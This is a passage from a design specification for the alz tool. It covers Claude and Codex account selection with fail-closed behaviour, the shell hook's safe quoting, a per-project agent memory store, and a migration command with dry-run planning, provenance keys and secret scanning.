1 and 2) or implicit (steps 3 and 4), or when, in an allowed repository, step 4 is skipped
because of a cache miss, a changed declaration, or a recorded source that is no longer in
the stack. Then alz never uses the default account, and never a newly declared account:
- `alz run` and `alz use` fail before anything starts, exit non-zero and name the fix. For
  a missing folder they list the account folders that exist by name only; on a cache miss
  they say to run `alz build`; on a changed declaration or source, `alz account allow`.
- The shell hook warns and always sets the variable of each target that the recorded entry
  or the declaration names:
  - to the chosen account's folder when that folder is missing;
  - to the recorded account's folder on a cache miss while the recorded source is still
    in the stack; when the recorded account is `default` (or the configured `default_name`)
    the variable is unset, because the approved account is the default account;
  - to the blocked folder, `~/.claude-alz-blocked` or `~/.codex-alz-blocked`, when the
    declaration changed or is gone, the recorded source is no longer in the stack, several
    client layers declare (a conflict), or the repository's `layer.yaml` cannot be read.

  Whether an account folder exists is decided from one listing of `$HOME` (§9.1): a
  directory or a link named `.claude-<name>` or `.codex-<name>` exists, nothing in it is
  opened, and `alz-blocked` never counts as existing.

  alz never creates the blocked folders, and `alz account init` refuses the name
  `alz-blocked`. A tool whose variable names a folder that does not exist behaves as
  follows (§12 item 18), and both count as failing closed (owner decision 8 in TASK-50.1):
  - Claude creates the folder with mode `0755` (the umask default, not the `0700` that
    `alz account init` uses) and starts logged out; an interactive start offers to log in.
    So `~/.claude-alz-blocked`, or a missing named folder, comes into existence at the
    first such Claude start, and a login there would make it usable.
  - Codex refuses to start (`CODEX_HOME points to … but that path does not exist`) and
    creates nothing.

  `alz doctor` does not count the blocked folders as accounts, but warns when one exists
  (TASK-50.4), so the person can delete it; given the behaviour above, only
  `~/.claude-alz-blocked` is expected to appear.
- `alz account which` reports `layer step skipped (<reason>); fails closed`, what the hook
  applies (the missing folder, the recorded account or the blocked folder), and the fix
  command. The fix is `alz account init <name>` for a missing folder (with the account
  folders that exist, by name), `alz build` for a cache miss, `alz account allow` for a
  changed declaration or source, `alz account allow --remove` when the layers no longer
  declare an account, removing one declaration and then `alz build` for a conflict, and
  repairing `<root>/layer.yaml` for a manifest that cannot be read. A named account whose
  folder is missing is reported as `<step> step names <name>, but <folder> does not exist;
  fails closed`; for the reserved name `alz-blocked` the fix says the name is reserved instead of naming `alz account init`. A target that the allowed entry does not name is skipped without failing.

This amends decision-15's "falls back to the default account" (decision-16).
**Values set outside alz** (resolver and `alz account which` built, TASK-50.10; the hook that
exports the markers, TASK-50.6; `alz run`, TASK-50.3; decision-17). The shell hook
exports, next to each variable it sets, a marker that holds the exact value it set:
`ALZ_SET_CLAUDE_CONFIG_DIR` and `ALZ_SET_CODEX_HOME`. A current value that differs from its
marker, or that has none, is foreign: alz leaves it alone and warns once that it was
`set outside alz`, and it takes the place of steps 3 to 5. An explicit `--account` (steps 1
and 2) replaces it. The marker also gives `alz account which` its `environment` source. A
variable that is set but empty is foreign (without a marker that holds the empty text); an
unset variable never is, and a marker without its variable is stale and ignored.
- When `__MISE_DIFF` or `DIRENV_DIFF` exists, the warning adds `mise or direnv is active
  here`. alz checks only that these variables exist. It never reads, decodes, prints or
  logs their values: each holds every variable mise or direnv set, with its value, secrets
  included, and neither encoding is a stable interface (§12 item 20).
- **Limit.** Claude applies `env.CLAUDE_CONFIG_DIR` from user settings (the chosen
  folder's own `settings.json`), from `--settings` and from managed settings over the value
  alz set, at least for the session's subprocesses (§12 items 10 and 15). alz never reads
  those files, so it can neither see this nor warn about it. Project and local settings
  cannot set the variable, because Claude drops it there, so for Claude the rule that
  layers cannot set it (§7.9) is defence in depth.
- **Limit.** A Codex `shell_environment_policy` that alz did not generate, in a hand-written
  project `.codex/config.toml` or in the account's own `config.toml`, can change or drop the
  variables for Codex's shell commands (§12 item 15). alz never reads those files, so this
  is outside its control.
**What a session passes on** (tool facts, no alz behaviour; §12 item 15). Claude's hooks,
its Bash tool and its stdio MCP servers inherit `CLAUDE_CONFIG_DIR`, unless
`CLAUDE_CODE_SUBPROCESS_ENV_SCRUB=1` removes it from all three or
`CLAUDE_CODE_MCP_ALLOWLIST_ENV=1` gives MCP servers only a baseline environment. Codex's
hooks inherit `CODEX_HOME` from the environment the session started with, and its shell
commands get it through `shell_environment_policy` (by default the whole environment).
Codex's stdio MCP servers do not inherit `CODEX_HOME` or `CLAUDE_CONFIG_DIR` unless the
server's `env_vars` lists them, so an MCP server that runs `codex` or `claude` uses the
default account. The same holds for a Codex shell command whose policy leaves the
variables out (`include_only`, or an `inherit` other than `all`).
**`alz use` stays in the shell** (the argument is built, TASK-50.10; `alz use`, TASK-50.6).
`alz use` keeps its choice in unexported shell variables held by the `alz` shell function,
which passes the choice to `alz run` as `--account`, and to the hook's resolution and to
`alz account which` as `--use <target>=<name>` (repeatable, once per target); that is the
`use` source. An unknown target, an invalid name, a target named twice or a positional
argument is a usage error. An exported `ALZ_USE_<TARGET>` or any other environment variable is
never read as an `alz use` choice, so a forged one changes nothing.
**Shell hook** (TASK-50.6). `alz run` (TASK-50.3) starts one tool with the variable set and
needs no hook. A program cannot change its parent shell's environment, so, as with mise,
`alz use` and switching by folder need the hook from `eval "$(alz activate zsh)"` (or
`bash`). The hook defines the `alz` shell function that `alz use` needs, and runs when it
is loaded and at each prompt where the working directory changed. It then sets each
target's variable and marker to the resolved account, or unsets them where the default
account applies. Only `alz use` changes a foreign value. Because the output is evaluated:
- the output contains only lines `export NAME='value'` and `unset NAME`, for the account
  variables and the `ALZ_SET_*` markers;
- each value is built from `$HOME` and a validated account name, never from other text,
  and is single-quoted with every `'` written as `'\''`;
- every message goes to standard error, sanitised as in §9.4 (home shown as `~`, control
  characters removed);
- the activate script quotes every expansion.
**Shared and per-account items** (TASK-50.5; decision-17, which amends decision-16's
"init shares config only"). `alz account init <name>` shares nothing by default: it creates
the named account folders with mode `0700` and makes no link, so each account starts with
its own user-level configuration. Personal agents and skills still reach every alz
repository through `alz build` at project scope, the same in every account (§8.4). The user
can share an item on purpose with `--share <item>`, which links the account's item to the
default account folder's copy and prints a warning that names the item's limits (below).
`--share` accepts only the items in the table's middle column, written without the slash
(`agents`, `commands`, `CLAUDE.md`, `skills`, `plugins`, `settings.json`, `projects`,
`AGENTS.md`, `sessions`, `memories`; `skills` applies to both targets), and rejects anything
else before planning. Both tools read linked items and write through the links
(§12 item 14):

| Target | Per account; shared only with `--share` | Always per account, never linked |
|---|---|---|
| `claude` | `agents/`, `commands/`, `CLAUDE.md`, `skills/` and `plugins/` (entry by entry, below), `settings.json`, `projects/` | logins and MCP OAuth logins (the Keychain entry keyed to the folder, or `.credentials.json`); `.claude.json` (workspace trust, per-project state, user MCP servers); `synced/` and `.trash/` inside `skills/` and `plugins/`; prompt history; file checkpoints |
| `codex` | `AGENTS.md`, `skills/`, `sessions/`, `memories/` | logins (`auth.json`, or a keyring entry keyed to the folder); `config.toml` |

Limits of opting in (`docs/target-facts.md` §12.1):
- Claude `skills/` and `plugins/` are linked entry by entry. `--share skills` or
  `--share plugins` creates a real `skills/` or `plugins/` folder (mode `0700`) in the
  account and links each entry of the default copy except `synced` and `.trash`, where
  claude.ai's sync writes each account's organisation items. A whole-folder link would put
  every account's synced items in one folder, where the other accounts load them and each
  sync removes the others' (change C4). An entry that already exists in the account is left
  alone and listed, never moved aside, because a backup inside `skills/` would load as a
  skill. Entries added to the default copy later are linked by running the command again.
  Per-entry links load for skills (SMOKE). For `plugins/`, whose entries are files that
  Claude rewrites (`installed_plugins.json`, `known_marketplaces.json`), they are not
  verified yet; TASK-50.5 records that fact before it builds `--share plugins`.
- With `plugins` shared, Claude records each plugin's install path under the folder of the
  account that installed it (change C10), so deleting that account folder can break the
  plugin for the other accounts. Install plugins from the default account.
- Codex rewrites `skills/.system/` at start with the skills of its own version. With
  `skills` shared it writes through the link into the shared folder, so accounts started
  with different Codex versions rewrite it at each switch (change C5).
- `settings.json` carries the keys that carry or pin a login (`apiKeyHelper`, `env` tokens,
  `forceLoginMethod`, `forceLoginOrgUUID` and others; §12 item 16), so sharing it shares
  them.
- Whether Codex keeps a linked `sessions/` or `memories/` or replaces it needs a login to
  observe (owner check O7). Claude's `projects/` was not tested as a link; TASK-50.5
  records that fact before it builds `--share projects`.

**`alz account init` safety** (TASK-50.5).
- It refuses the names `default` and `alz-blocked` (the blocked folders, above) and the
  configured `default_name`.
- It uses `lstat` throughout. It refuses when an account folder, or the parent of a shared
  item (the account folder, or the account's `skills/` or `plugins/` for an entry), is a
  symbolic link, or when an account folder's real path is the default folder.
- It plans every step before it acts, and changes nothing when the plan has any problem.
  `--dry-run` prints the plan and stops.
- It creates folders with mode `0700`. It links only items named with `--share`, and only
  those that exist in the default folder.
- It moves an existing whole item aside only by renaming it in the same folder to
  `<item>.alz-backup-<UTC timestamp>` (for example `agents.alz-backup-20261122T101500Z`),
  never by copying and never over an existing backup. A backup name never matches
  `.claude-*` or `.codex-*`, so account discovery (§8.4) never takes a backup for an
  account folder. Entries of Claude's `skills/` and `plugins/` are never moved aside
  (above).
- Running it again with the same arguments changes nothing, unless the default copy of a
  shared `skills/` or `plugins/` gained an entry, which it then links.
**Trust is per account** (TASK-50.4). Workspace trust lives in per-account state, which alz
never opens, so alz never determines whether a repository is trusted. Claude keeps it in the
folder's `.claude.json`, keyed on the repository root (the main checkout for a worktree);
Codex keeps it in the folder's `config.toml` (§12 items 10 and 11). `alz doctor` prints a
static notice that trust is per account, so a repository trusted on one account needs
accepting again on another.
**Logins kept outside the account folder** (tool facts; §12 items 12 and 17).
- **Limit.** For Claude, account selection separates only the logins Claude keeps per
  folder: `/login` credentials and MCP OAuth logins, in the Keychain entry keyed to the
  folder or in `.credentials.json`. Anthropic profiles in `~/.config/anthropic` (with
  `ANTHROPIC_PROFILE`), Console sign-ins without an API key, credentials in environment
  variables (`ANTHROPIC_API_KEY`, `ANTHROPIC_AUTH_TOKEN`, `CLAUDE_CODE_OAUTH_TOKEN`) and
  cloud-provider credentials are shared by every folder, and several of them take
  precedence over `/login` (change C3).
- **Known limit: Codex MCP logins** (the owner has deferred this decision). In Codex's
  default credential mode, MCP OAuth logins are stored in the OS keyring, when one is
  available, under the server's name, URL and headers, not under the account folder, so
  every `CODEX_HOME` on the machine shares one login per server. Account selection does not separate them
  (`docs/target-facts.md` §12 item 17, change C2; read from source, owner check O3).
**No generated output** (built, TASK-50.10). The build writes no account value into any generated
file or the lock and sets no variable, so the output stays byte-identical whatever account
is chosen.
**Layer format.** `account` is a new `layer.yaml` field. Unknown fields are a schema error
(§5.1), so a layer that declares it needs the minor release that ships TASK-50.2, and §5.1
lists the field from that release on. The new build error for layers that set the account
variables (§7.9) can fail a build that passes today, so it needs a release note too. The
user config, the allow state and the commands in §10 are new user-facing surface;
generated output does not change, and the cache index lives in the cache.

### 7.14 Project memory and handoff

*TASK-153, decision-47. The tool facts are in `docs/target-facts.md` §19. Built by TASK-153.3: the
store, `memory.id`, the Claude wiring (`autoMemoryDirectory`, the floor warning), the `AGENTS.md`
line, and the store in `alz ls` and `alz doctor`; by TASK-153.9.2, the warning `memory-migrate`.
Planned: the handoff (TASK-153.4), the Codex wiring (TASK-153.6), the provider contract and its
verbs (TASK-153.7) and the per-person memory mode (TASK-153.9.5, decision-52); each is marked where
it stands below.*

Agent tools keep their own memory per account: Claude's auto memory defaults to a folder inside the
account folder (target-facts §19.1), and Codex keeps its memories in `CODEX_HOME` (§19.3). Switching
accounts or tools therefore loses what the agent learned and where the last session stopped. This
section makes memory and the handoff per project: the same on every account and every tool of one
machine, and kept apart per client.

```yaml
memory:                        # repo stack manifest (§5.2); absent: alz wires no memory
  id: billing-api              # the project's memory id
```

**The store.** Each project gets one folder on each machine, the project store:
`~/.local/share/agent-layerz/memory/<client>/<id>/`, where `<client>` is the name of the stack's
`kind: client` layer that may declare an account (§7.13 "Who may declare it"), or `_` when the stack
has none, and `<id>` is `memory.id`. `<id>` follows the account name rule (§7.13 "Account names"), so
no path or secret can enter it. The store lies outside every repository, so nothing in it is
committed, and outside every account folder, so every account reaches the same one. Two clients never
share a store, because `<client>` is part of its path and alz never routes a note across that segment
(TASK-45). The store holds the tool's memory index and notes, `handoff/` (below) and, later,
`inbox/` for notes waiting for review. alz never reads the store during a build; the build only names it
and lists its names, opening no file, for the warning `memory-migrate` (**Detecting unmigrated
memory** below; built, TASK-153.9.2).

Built (TASK-153.3). The path is written with a trailing `/`. The client layer is each layer after
the first that is `kind: client`, private or confidential, and outside the repository (the rule of
§7.13 "Who may declare it", whether or not the layer declares an account). When several layers
qualify, no client segment can be chosen without routing across clients, so the build fails with
the error `memory` at `layer.yaml`, naming the layers and writing nothing; the stack keeps one
client layer. `alz ls` and `alz doctor` show the store (§10.3). The store is not created by the
build, so a build writes nothing outside the repository.

**Wiring each target.** With `memory` set:
- Claude: `.claude/settings.json` gets `autoMemoryDirectory` with the store's path written from `~/`,
  so it is the same text on every machine and needs no local output (target-facts §19.1: honoured from
  the committed project file, `~/` expanded). `autoMemoryDirectory` becomes a generated key: a layer
  that sets it in `settings.yaml` gets the error of §7.9 for first-class keys, naming the layer
  (`'claude.autoMemoryDirectory' is set through memory.id in the repo manifest`). A layer that sets the floor
  field `blockReadsOutsideWorkingDirectories` (§7.6) together with `memory` gets a build warning,
  because Claude then neither loads nor saves memory in a folder that repository settings choose
  (§19.1); the person then sets `autoMemoryDirectory` in their own user settings instead.
  Built (TASK-153.3): the warning is `claude-memory` (§10.1), one for each layer that sets
  `block_reads_outside`, placed at that layer's `permissions.yaml`; the key is still written and
  the build succeeds.
- Codex (with the Codex adapter, TASK-126; planned, TASK-153.6): a `SessionStart` hook prints the
  store's index and the latest handoff, because Codex's own memories cannot be moved (§19.3);
  `writable_roots` gets the store.
- Every target: `AGENTS.md` gets one line that names the store and its `handoff/latest.md`, so an agent
  whose hooks do not run still finds them. Built (TASK-153.3): the line is the only text of a section
  `## Project memory`, placed after the layers' sections and before the Commits section (§7.12),
  which stays the last. It counts towards the instruction budgets and reads, with the store's path
  written from `~/` as in `autoMemoryDirectory`:

  ```markdown
  ## Project memory

  Project memory is kept outside this repository, in `<store>`; the latest handoff is `<store>handoff/latest.md`.
  ```

**Handoff.** *(Planned, TASK-153.4; nothing here is built.)* A handoff record is a Markdown file with a fixed shape: frontmatter with `session`,
`tool`, `event` (`stop`, `pre-compact`, `post-compact`, `session-end` or `explicit`) and `written`
(UTC), then four parts with fixed headings: `Done`, `Files touched`, `Open items`, `Next step`
(TASK-49). It never names an account. Records live in the store's `handoff/` folder, one per session
(`<session>.md`, so parallel sessions never overwrite each other), and `latest.md` is a copy of the
newest. They are written three ways:
- automatically, by command hooks alz generates with `memory` set: on `Stop` (each turn; the record is
  rewritten, so a session that ends without `SessionEnd` still leaves one), `PreCompact`, `PostCompact`
  (which saves the compaction's own summary, the one model summary that costs no extra call) and
  `SessionEnd`. These hooks read only their input and the transcript that the input names for the
  current session, never another session's transcript and never a file in an account folder;
- explicitly, by the `/handoff` command, which writes the richer record with `event: explicit`;
- never by a prompt or agent hook, which can only return a decision (§19.2).

A `SessionStart` hook prints `latest.md`, up to the target's context limit, so the next session on any
account or tool starts from it. Memory hooks are never `locked` and never `on_fail: deny`: a hook that
cannot run (on Windows without Git Bash, §7.5 and TASK-151.6) loses only its capture, never the
session. Hook scripts need no alz binary, because teammates never run alz.

**Secrets.** *(Planned, TASK-47 and later tasks; nothing here is built.)* Every path by which store content leaves the machine's store is scanned with the secret
scan of §9.2 first, and a finding stops it: committed agent memory (`alz check`, TASK-47), promotion of
a lesson into a layer (TASK-46), and, when they come, migration, digest and sync. Migration scans what
enters the store instead, and a finding skips that note (**Migrating existing memory** below). The
store itself is created with mode `0700`.

**Migrating existing memory.** *(TASK-153.9, decision-51. The key, the plan and its laws are built as a
pure core (TASK-153.9.1), the warning below (TASK-153.9.2) and `alz memory migrate` (TASK-153.9.3)
are built.)* Before a repository sets `memory`, Claude keeps a developer's auto memory in each account folder, at
`<account>/projects/<key>/memory/`. `<key>` is the main worktree's root path with every character
other than an ASCII letter or digit written as `-`, one `-` per UTF-16 unit, so a character outside
the Basic Multilingual Plane gives two (target-facts §19.1; the non-BMP count is UNVERIFIED there).
The path is taken as its components joined with `/`: empty components and a trailing `/` are
dropped, and a `.` or `..` component refuses the key. Or `<key>` is the value of
`CLAUDE_CODE_PROJECT_DIR_NAME` when that is set to a single path component. Once the build writes
`autoMemoryDirectory`, that memory is no longer loaded. Nothing deletes it; `alz memory migrate`
copies it into the store, and a person who never runs alz copies it by hand (the README's Project
memory section). Codex memories cannot be moved (§19.3) and are not migrated.

**Detecting unmigrated memory.** *(Built, TASK-153.9.2.)* With `memory.id` set, `alz build` and
`alz doctor` list the names in `<account>/projects/<key>/memory/` of each Claude account folder that
`alz doctor` counts (§10), and the names in the store, and open no file in either. `<key>` is the
one of the main worktree's root, or `CLAUDE_CODE_PROJECT_DIR_NAME` when that is a single path
component. The main root is taken from the text of the repository's own `.git` when that is a
regular file holding `gitdir: <main>/.git/worktrees/<name>` (a linked worktree), the path cleaned
lexically; `.git` is opened relative to the repository root without following a link or blocking on
a pipe, and the path in it is never opened. Any other `.git`, or none, makes the repository its own
main worktree. A name is listed only for a regular file: a link, a folder or any other entry is not a
note, and a name that is not a note name (below) is not counted. Each account folder that holds
names ending in `.md` that the store lacks, the names compared as in **The plan** below, gets one
build warning `memory-migrate` at `layer.yaml`: `<n> memory notes in <folder> are not in the
project store; run alz memory migrate` (`1 memory note in <folder> is not in the project store;
run alz memory migrate` for one), `<folder>` the account folder written from `~/`, or as it is when
it lies outside the home folder. `alz doctor` shows it with the build's diagnostics; it is not a
doctor problem and does not change its exit code. `alz check` never looks, so the Stop hook stays
quiet. A memory folder whose real path was already listed under an earlier account folder (a
linked `projects/`) is reported once, under the first. A key alz cannot name (over 200 characters,
a `.` or `..` component, an override that is not one component) gives no warning and no error. The
warning stays while a name is missing from the store, including a note left behind on purpose.

**Moving existing memory.** *(Built, TASK-153.9.3.)*
*Who may run it.* `alz memory migrate` reads note contents, so only a person may run it, the dry
run, included: it refuses and changes nothing without a terminal or inside an agent session,
checked as `alz account allow` checks it (§10), before any file system call. There is no `--yes`.

*What it needs.* `memory.id` in the manifest (without it there is no store, and the command refuses),
and the layers in the layer cache: the stack is read from the cache alone, as account resolution
reads it (§7.13 "No fetch on resolve"), so a cache miss refuses and says to run `alz build`. Nothing
is fetched. It can run before the first build that writes `autoMemoryDirectory`.

*The key.* `<key>` is trusted more strictly than the names-only detection trusts it. For a linked
worktree the `.git` pointer names the main worktree, and the pointer is bound by git's own
back-pointer: `<gitdir>/gitdir`, read through the component walk (no link is followed, at most 8 KiB),
must name this checkout's `.git`, as written or by real path; otherwise the command refuses. A
`CLAUDE_CODE_PROJECT_DIR_NAME` that is set while `__MISE_DIFF` or `DIRENV_DIFF` is set must equal the
key of the root, or the command refuses, as an `XDG_*` variable that mise or direnv moved is refused
(§7.13): the environment of a repository cannot silently redirect what is read. A refused key names
the manual procedure of the README's Project memory section. The dry run prints the key and each
memory folder it reads.

*Sources.* The memory folders of the account folders that `alz doctor` counts, in that order:
`CLAUDE_CONFIG_DIR` when set to an absolute path, `~/.claude`, then each `~/.claude-*` in name
order, never a blocked folder. The path to a memory folder may pass through links, but its real
path, found one component at a time, must lie in an account folder; otherwise it is reported and
not read: one helper decides this for the names-only detection and for this command, and a link that
leads out of the account folders is not listed either. A folder named like an account whose real path is
a blocked folder, or lies inside one, is no account folder: blocked folders are compared by real path. A folder whose real path is `$HOME`
or above it holds every account folder and is none either, and a memory folder whose real path lies
within a blocked folder is not read.
Folders with the same real path are read once, under the first name. A memory folder that does not lie
below `$HOME` cannot be written from `~/`, so it is reported and not read, and its notes move by hand.
The folder is opened by its real path one component at a time with `O_NOFOLLOW`. A source note is a
regular file directly in the folder whose name ends in `.md`, does not start with `.`, has no
control character and is at most 255 bytes, opened without following a link (`O_NOFOLLOW`,
`O_NONBLOCK`, checked with `fstat` on the handle) and at most 1 MiB in size. A regular file that
cannot be opened is listed as skipped, `cannot be read`. Anything else in the folder is listed as skipped with its reason and never opened. A key
longer than 200 characters gets a hash from Claude that alz does not compute (§19.1), so the
command refuses and names the manual procedure.

*The plan.* The command first plans; the plan is a pure function of the source notes and the
store's files, so the same inputs always give the same plan, whatever the order in which the
entries of a folder are listed on disk. The order of the folders does matter: it is the order of
the account folders above. Names are compared as a file system that ignores case sees them, after
Unicode normalisation form C and lower-casing (macOS and Windows file systems are case-insensitive,
and APFS also ignores the normalisation form): `Foo.md` and `foo.md` are one name here. This is
not the fold of §4.3 (NFD, then ASCII lower case), and the two stay apart on purpose: §4.3 decides
which paths of a build collide or are protected, so a wrong join refuses a build or hides a file
and the narrow rule is part of what a build writes; here a wrong join only keeps a second copy,
while a missed one could let a write replace a note on a case-insensitive file system, so the rule
errs wide. For each
source note, in folder order and then name order, exactly one of:
- *copy*: the store has no file of that name, and no earlier source note of that name was planned;
- *same*: the store, or an earlier source note, already holds that content under that name: its
  bytes are equal, or its `alz_source_sha256` (below) is the note's SHA-256, or the note is an
  unedited copy of the stored one, or of the note that the stored one is a copy of, or differs from
  it only in the lines of alz's provenance keys (**Moving memory back to an account**, "Round
  trips"). Identical notes are kept once;
- *keep both*: the name is taken by different content. The note is copied to
  `<stem>.alz-<h>.md`, `<stem>` its name without `.md` and `<h>` the first 8 hex digits of its
  SHA-256, and reported. When that name holds the same content already, it is *same*, and when
  it holds other content the note is skipped, so nothing is overwritten. A stem that would take
  the name over 255 bytes is cut at a character boundary;
- *skip*: it is not a source note, the secret scan below finds something in it, or both names
  hold other content.

`MEMORY.md`, and every name that is the same name by the comparison above (`memory.md`), is the
index and is merged instead; a store file with such a name is the store's index, never a note, so
no note is copied over it. The store's index keeps the name it has: a store whose index is
`memory.md` is merged into `memory.md` and no `MEMORY.md` is created beside it (a new index is
`MEMORY.md`), and a store folder in which two files have such names is refused, because the
index could not be told from the other. A source index that starts with a UTF-16 byte order mark
is converted to UTF-8 text before it is merged, and one that is not well-formed UTF-16 is skipped,
with that reason; an index in the store that starts with a UTF-16 byte order mark is left as it is,
the plan says that no line can be added, and the notes are copied all the same. When the store has
no index, the first source's is taken byte for byte (as UTF-8 text, when it was UTF-16);
then each later one adds, in its order, each line that is not already in the result (a leading
UTF-8 byte order mark and trailing white space ignored, and an added line never carries a mark),
and a blank line only as the separator before a line that is added, and not when the result
already ends with one. Each *keep both* note adds the line
`- [<name> (migrated copy)](<<stem>.alz-<h>.md>)` when the index lacks it, the target in `<...>`
so a name with a space or a `)` is still one link; `\`, `[` and `]` are escaped in the text, and
`\`, `<` and `>` in the target. A merged index longer than 200 lines gets the warning
`MEMORY.md has <n> lines; Claude loads the first 200`; the command that prints the plan (TASK-153.9.3)
produces it.

*Provenance.* Each copied note other than `MEMORY.md` records where it came from: two keys,
`alz_migrated_from` (the source path written from `~/`, in single quotes as §10.2 writes strings)
and `alz_source_sha256` (64 lowercase hex digits), are inserted after the opening line of its
frontmatter when it starts with a `---` line closed by a later `---` line, and otherwise put
before it as a frontmatter of their own. The rest of the note is kept byte for byte, and the
inserted lines end as the opening line does (`\n` or `\r\n`). A leading UTF-8 byte order mark
belongs to the opening line: the frontmatter is looked for after it, the keys go after it, and a
new frontmatter goes after it too, so the mark stays first. A line of either key that the
frontmatter already has, with the indented lines that continue it, is dropped first, so no key is
doubled. A note whose frontmatter already holds `alz_source_sha256` with 64 lowercase hex digits
(in single or double quotes or none) is copied unchanged, and so is a note that starts with a
UTF-16 byte order mark, which cannot take UTF-8 lines.

*Dry run, then apply.* `alz memory migrate` prints the plan and changes nothing; it ends with
`to apply: alz memory migrate --apply <plan>`, `<plan>` the first 12 hex digits of the plan's
SHA-256. `alz memory migrate --apply <plan>` plans again, and when the digest differs it prints
the new plan, says that the sources or the store changed, and changes nothing. When it matches it
applies the plan through the store's one writer in `alz-io`, under the lock file
`<store>.alz/lock` (created with `O_EXCL`; one that exists refuses, and is never removed by another
run). Under the lock the store is read and planned again, and the run goes on only when the digest is
still the one given:
- it creates the store and its missing parent folders with mode `0700` when they do not exist, and
  refuses a store whose real path lies in a repository, an account folder or a git work tree, the
  checks that `allowed.yaml` passes (§9.1);
- before the first write it takes a backup in `<store>.alz/backup/<UTC time>/` (mode `0700`): the
  store's `MEMORY.md` when there is one, and `ledger.txt`, which lists each file the run adds with
  its source path. Undoing a run is restoring that `MEMORY.md` and removing the listed files;
- it creates each new file with mode `0600` only if it does not exist, so a file that appeared
  since the plan stops the run, with what was done so far listed; and replaces `MEMORY.md` through
  a temporary file in the store and a rename, after opening it again just before the rename (no link
  followed) and finding it as it was read under the lock: an index that a session saved since then
  is not replaced, and the run stops, leaving the notes it wrote. Run the command with no Claude
  session open in the repository. A store index that is not a regular file, or two store files that
  are the index's name to the file system, refuses before anything is written.

It never writes, renames or deletes anything in an account folder, and never overwrites a store
file other than `MEMORY.md`. A plan with nothing to copy, keep or merge prints `nothing to
migrate`, writes nothing and takes no backup, so a second run changes nothing.

*Secrets.* Every source note, `MEMORY.md` included, is scanned with the built-in secret scan of
§9.2 before it is planned, after it is turned into text as the leak guard turns a file (§9.2: UTF-16
after a byte order mark, otherwise UTF-8 with invalid bytes replaced, the mark and every NUL
removed). A note with a finding is skipped, reported with the scan's rule and never its text, and
the rest of the plan still applies. Copying it would put it in the store that every account and
every later exit reads (**Secrets** above).

*Output.* On standard output, after a first line `memory migrate: <store> (dry run)` or
`memory migrate: <store>`: `key: "<key>"` (escaped as a name is), one line `source: <folder>` for each memory folder read (and
`skip folder <folder>: <reason>` for one that exists and was not), then one line per source note and
one for the index. A note name is printed as §10.1 class 2 (escaped, in double quotes), a folder
as class 1 (stripped): `copy "<name>" (from <folder>)`, `same "<name>" (from <folder>)`,
`keep both "<name>" as "<stem>.alz-<h>.md" (from <folder>)`, `skip "<name>" (from <folder>): <reason>`
and `merge MEMORY.md: <n> lines added`, then the warning `MEMORY.md has <n> lines; Claude loads the
first 200` when it applies. A dry run ends with `to apply: alz memory migrate --apply <plan>`, or with
`nothing to migrate` when the plan writes nothing; an applied run is followed by `created <n> files`,
`index: wrote "<name>"` when it wrote the index, and `backup: <backup folder>`, the folder written from
`~/`. A secret finding is printed by the rule's name and never its text. A run that stops after a file
already exists names what it wrote, leaves it, and names the ledger. Exit 0 when the plan
was printed or applied in full, or there is nothing to migrate; 1 when it refuses, when the digest
differs, when a note was skipped for a secret finding, or when a write fails; 2 for a usage error.

**Memory mode.** *(Built, TASK-153.9.5.1 and TASK-153.9.5.2, decision-52; `alz memory migrate --to
account`, which brings the notes along, is TASK-153.9.5.3.)* Claude loads one auto memory folder per session, so each person chooses one of two modes for each
clone. In *project* mode Claude's auto memory is the project store; in *account* mode it is Claude's
default folder `<account>/projects/<key>/memory/` of the account Claude runs on. A repository's
`memory.id` makes project mode the default for everyone; without it account mode is the only mode and
none of this applies. Account mode moves only Claude's auto memory: the store, the handoff and the
`AGENTS.md` line stay per project.
- The opt-out is one key in the top-level object of the person's `.claude/settings.local.json`, in the
  folder where Claude reads it (target-facts §19.1): `"autoMemoryDirectory": ""`. Local settings beat
  the committed value, and the empty value sends Claude to the default folder of whichever account
  it runs on, so the opt-out is per person and follows account switches. Removing the key returns to
  project mode. `null` does nothing, a user-level setting cannot work (project settings beat user
  settings), an absolute path to one account's key folder pins that folder and is not account mode,
  and `autoMemoryEnabled: false` turns memory off. The empty value rests on observed, undocumented
  behaviour (target-facts §19.1, Claude Code 2.1.326), so the pinned path `~/<account
  folder>/projects/<key>/memory/` is the documented fallback; it does not follow account switches.
  alz never writes the file (§4.5), and the person keeps it out of git: a tracked file counts as the
  repository's, so its `""` would put every teammate in account mode.
- The mode is a pure function of the `autoMemoryDirectory` and `autoMemoryEnabled` values of the
  local, project and user scopes and of `CLAUDE_CODE_DISABLE_AUTO_MEMORY`. The highest scope that
  sets `autoMemoryEnabled` decides whether memory is off (`false`), and the variable outranks it. Else
  the highest scope that sets `autoMemoryDirectory` (local, then project, then user; absent and
  `null` are not set) decides, and its value is: the store's path, with `~/` or as the absolute path
  it expands to, with or without a final `/` and with empty and `.` components ignored (`..` is not
  resolved): *project*; empty, relative, holding a variable, or in a Windows form, none of which
  Claude uses (it answers with the default folder, not with a lower scope's value; the Windows forms
  were not observed): *account*; any other POSIX absolute or `~/` path: *pinned*, a folder that is
  not the store and does not follow account switches. These fallbacks and the order of the scopes
  for `autoMemoryEnabled` are observed on Claude Code 2.1.326, not documented (target-facts
  §19.1). When no scope sets it, Claude's default folder applies: *account*, with no
  source. The result carries the scope that decided. alz reads only the repository's own files for
  this (never user or managed settings, never `--settings`), so a result is what the repository
  decides for this clone; `alz ls --live` compares it with the folder Claude reports.
- `alz memory use account|project` prints, and writes nothing (§4.5 stays as it is): the file's path
  and whether it exists and whether git tracks it, the mode today, the line to add
  (`"autoMemoryDirectory": ""` for account mode) or the key to remove (for project mode), whether the
  file already has the key, a reminder to keep the file out of git, and what happens to the notes (they
  stay where they are; in project mode, `alz memory migrate` copies the account's notes into the store).
  It needs `memory.id`; without it, or without a repository or a usable `layer.yaml`, it is the error
  `memory-use` (exit 1) with nothing on standard output. When it cannot read the local file it says why
  and still prints the line. It reads no account folder, so anyone may run it, an agent included.
- `alz doctor` shows `memory mode: <mode> (<source>)` after the `memory store:` line, and `alz ls` the
  same text as the `mode` row of its `memory` section (§10.3). The text is `project (memory.id)`,
  `project (<file>)` when the local file names the store itself, `account (<file>)` for the file whose
  value Claude does not use, `account (no autoMemoryDirectory is set)`, `other folder <folder>
  (<file>)`, `off (<file>)`, `off (CLAUDE_CODE_DISABLE_AUTO_MEMORY in this shell)` or `unknown
  (<reason>)`. In account mode both add the warning `warning: memory mode is account: Claude keeps
  this repository's memory in the folder of the account it runs on, so switching accounts starts from
  that account's notes; alz memory use project`, and doctor adds `note: <n> notes in the project store
